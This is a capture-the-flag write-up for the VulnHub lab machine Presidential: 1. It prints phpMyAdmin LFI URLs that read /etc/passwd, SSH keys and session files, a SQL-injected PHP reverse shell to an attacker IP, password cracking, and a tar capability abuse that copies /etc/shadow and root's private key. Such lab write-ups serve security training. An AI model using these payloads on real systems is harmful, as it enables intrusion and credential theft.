---
description: >-
  Presidential: 1 VulnHub Linux machine writeup covering Web Enumeration,
  Information Leakage, Virtual Hosting, Subdomain Enumeration, with practical
  enumeration, exploitation, foothold, and privilege e
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - vulnhub
  - vulnhub-machine
  - linux
  - presidential-1
  - web-enumeration
  - information-leakage
  - virtual-hosting
  - subdomain-enumeration
  - cracking-hashes-user-pivoting
  - penetration-testing
  - privilege-escalation
---

# Presidential: 1 VulnHub Writeup

{% embed url="https://www.vulnhub.com/entry/presidential-1,500/" %}

{% hint style="warning" %}
Skills:

* Web Enumeration
* Information Leakage
* Virtual Hosting
* Subdomain Enumeration
* Abusing phpMyAdmin - LFI to RCE (abusing PHP ID sessions)
* Cracking Hashes (User Pivoting)
* Abusing Capabilities (tar cap\_dac\_read\_search+ep) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../../../../.gitbook/assets/image (1932).png" alt=""><figcaption></figcaption></figure>

**IP address discovery with arp-scan:**

Using the arp-scan command to detect the machine's IP address:

```bash
arp-scan -I ens33 --localnet --ignoredups
```

<figure><img src="../../../../../../.gitbook/assets/image (1933).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**/ Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 192.168.71.145 -oG allPorts
```

<figure><img src="../../../../../../.gitbook/assets/image (1935).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap :**/ Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,2082 192.168.71.145 -oN targeted
```

<figure><img src="../../../../../../.gitbook/assets/image (1936).png" alt=""><figcaption></figcaption></figure>

#### Server scan with Wappalyzer:

Using Wappalyzer to determine that the server is using Apache and PHP programming language.

<figure><img src="../../../../../../.gitbook/assets/image (1947).png" alt=""><figcaption></figcaption></figure>

**Identify the target version with WhatWeb:**/ Using WhatWeb to scan the website and identify the version of the machine (Ubuntu) and Apache:

<div data-full-width="true"><figure><img src="../../../../../../.gitbook/assets/image (1937).png" alt=""><figcaption></figcaption></figure></div>

**Virtual hosting configuration for sub-domain search:**

Before you start searching for subdomains, configure the virtual hosting for the target to better target the information you want.

<figure><img src="../../../../../../.gitbook/assets/image (1938).png" alt=""><figcaption></figcaption></figure>

**Potential user identification on the site:**

Explore the site to identify potential users. In this case, two users, Kelly Bowen and Hugh Morgan, are identified as points of interest.

<figure><img src="../../../../../../.gitbook/assets/image (1939).png" alt=""><figcaption></figcaption></figure>

**Search for directories with Gobuster**

Use Gobuster with a list of directories to find hidden access paths. Identify three directories, one of which, "cgi-bin", presents a potential risk of vulnerability to [shellshock](../../../../../../web-vulnerabilities/shellshock-attack/) attack.

```bash
gobuster dir -u http://192.168.71.145/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 --add-slash
```

<figure><img src="../../../../../../.gitbook/assets/image (1942).png" alt=""><figcaption></figcaption></figure>

**Search files with PHP extension**

Perform a specific file search with the PHP extension using Gobuster to find relevant files. Discover a "config.php" file that, when interpreted, does not reveal any visible information.

```bash
gobuster dir -u http://192.168.71.145/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 --add-slash -x php
```

<figure><img src="../../../../../../.gitbook/assets/image (1948).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1949).png" alt=""><figcaption></figcaption></figure>

**Search for backup files (bak extension)**

Continue searching by specifically targeting backup files with the extension ".bak". Find a relevant file that may contain sensitive information.

<figure><img src="../../../../../../.gitbook/assets/image (1950).png" alt=""><figcaption></figcaption></figure>

**Get database credentials:**

Use the information extracted from the ".bak" backup file to get the database credentials.

<figure><img src="../../../../../../.gitbook/assets/image (1951).png" alt=""><figcaption></figcaption></figure>

**SSH connection attempt:**

Try to connect using the credentials obtained through SSH. Fail in the attempt because of the absence of a private key.

<figure><img src="../../../../../../.gitbook/assets/image (1954).png" alt=""><figcaption></figcaption></figure>

**Verify the validity of the "votebox" user on SSH**

Due to the old version of SSH, check whether the user "votebox" is a valid user of the system.

<figure><img src="../../../../../../.gitbook/assets/image (1955).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1956).png" alt=""><figcaption></figcaption></figure>

**Discovered subdomains with Gobuster**

Use Gobuster with a list of subdomains to explore possible subdomains. However, this attempt does not yield positive results.

```bash
gobuster vhost -u http://votenow.local/ -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 20 | grep -v "400"
```

<figure><img src="../../../../../../.gitbook/assets/image (1943).png" alt=""><figcaption></figcaption></figure>

**Alternative search of subdomains with a different dictionary:**

Repeat searching for subdomains using a different directory dictionary.

<figure><img src="../../../../../../.gitbook/assets/image (1944).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1945).png" alt=""><figcaption></figcaption></figure>

#### Identify yourself from the previously discovered ".bak" file.

<figure><img src="../../../../../../.gitbook/assets/image (1952).png" alt=""><figcaption></figcaption></figure>

**NCE vulnerability identification in phpMyAdmin**

After discovering that the phpMyAdmin version is vulnerable (4.8.1), use the SearchExploit tool to find corresponding exploits, and identify a [RCE ](../../../../../../web-vulnerabilities/owasp-top-10-vulnerabilities/vulnerability-local-file-inclusion-to-remote-code-execution-lfi-to-rce/)(Remote Code Execution) vulnerability.

<figure><img src="../../../../../../.gitbook/assets/image (1957).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1959).png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE:

Use the NCE vulnerability by injecting the following script into the URL to read the file "/etc/passwd":

<figure><img src="../../../../../../.gitbook/assets/image (1960).png" alt=""><figcaption></figcaption></figure>

```url
index.php?target=db_sql.php%253f/../../../../../../../../etc/passwd
```

<figure><img src="../../../../../../.gitbook/assets/image (1961).png" alt=""><figcaption></figcaption></figure>

**SSH private key recovery attempt of admin user**

Try to access the "admin" user's SSH private key using the following URL, but encounter an error:

```url
index.php?target=db_sql.php%253f/../../../../../../../../home/admin/.ssh/id_rsa
```

<figure><img src="../../../../../../.gitbook/assets/image (1962).png" alt=""><figcaption></figcaption></figure>

**Exploration of the internal ports of the private network**

Use the following URL to list the server's internal ports from the /proc/net/tcp file:

```url
index.php?target=db_sql.php%253f/../../../../../../../../proc/net/tcp
```

<figure><img src="../../../../../../.gitbook/assets/image (1963).png" alt=""><figcaption></figcaption></figure>

Save these ports to a data file for further analysis.

```bash
for port in $(cat data | awk '{print $2}' | awk '{print $2}' FS=":" | sort -u); do echo "[+] Port $port -> $((0x$port))"; done
```

<figure><img src="../../../../../../.gitbook/assets/image (1964).png" alt=""><figcaption></figcaption></figure>

**Identification of directory containing phpMyAdmin sessions**

By exploring the script, identify a directory containing phpMyAdmin sessions:

```url
/index.php?target=db_sql.php%253f/../../../../../../../../var/lib/php/sessions/sess_{}
```

<figure><img src="../../../../../../.gitbook/assets/image (1965).png" alt=""><figcaption></figcaption></figure>

## phpMyAdmin Vulnerability (Command Injection)

**Using phpMyAdmin session cookie for a command injection**

<figure><img src="../../../../../../.gitbook/assets/image (1966).png" alt=""><figcaption></figcaption></figure>

```url
index.php?target=db_sql.php%253f/../../../../../../../../var/lib/php/session/sess_38f8d56u6em5usl5fd9s9v3pe66qh7v1
```

<figure><img src="../../../../../../.gitbook/assets/image (1967).png" alt=""><figcaption></figcaption></figure>

#### This file interprets all query commands.

```sql
SELECT 'testing';
```

<figure><img src="../../../../../../.gitbook/assets/image (1969).png" alt=""><figcaption></figcaption></figure>

**SQL Command Injection to Get a** [**Reverse Shell**](https://www.revshells.com/)**:**

```sql
select '<?php system("bash -i >& /dev/tcp/192.168.71.128/443 0>&1"); ?>';
```

/_/_ Access to the machine finally passed:/_/_

<figure><img src="../../../../../../.gitbook/assets/image (1970).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization for Privilege Escalation:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### **Limit of access to /home/admin and discovery of a hashe password:**

See the access restriction to /home/admin, which requires authenticated access. In phpMyAdmin, observe the user "admin" with a hashe password, indicating the need to decrypt the password to access the file system.

<figure><img src="../../../../../../.gitbook/assets/image (1747).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../../.gitbook/assets/image (1953).png" alt=""><figcaption></figcaption></figure>

## Password Brute Force Cracking:

Create a "hash" file containing the hashe password and use John the Ripper to try to break it using a password list (rockyou.txt in this example):

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

**Displayed password**

```bash
john --show hash
```

<figure><img src="../../../../../../.gitbook/assets/image (1753).png" alt=""><figcaption></figcaption></figure>

#### **Switch to the `admin` User**

Use the decrypted password for the admin user and connect to the system as administrator

<figure><img src="../../../../../../.gitbook/assets/image (1748).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Use the `getcap` command to explore system capabilities. Identify an ability to list all documents in the system.

<figure><img src="../../../../../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

/_/_ Capture /etc/shadow file with tar/_/_

Create a folder in the /tmp directory and include the /etc/shadow file with the following command:

```bash
tarS -cvf shadow.tar /etc/shadow
```

Uncompress the archive in the /tmp directory. As a creator, modify the rights to view the contents of /etc/shadow.

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../../../../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture of private key.ssh with tar**

Capture the.ssh private key of the root user with the following command:

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../../../../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**SSH connection with captured private key:**

Use the captured private key to establish a SSH connection to the root user on the local machine.

```bash
ssh -i id_rsa root@localhost -p 2082
```

**Flag Obtained :)**

<figure><img src="../../../../../../.gitbook/assets/image (1752).png" alt=""><figcaption></figcaption></figure>
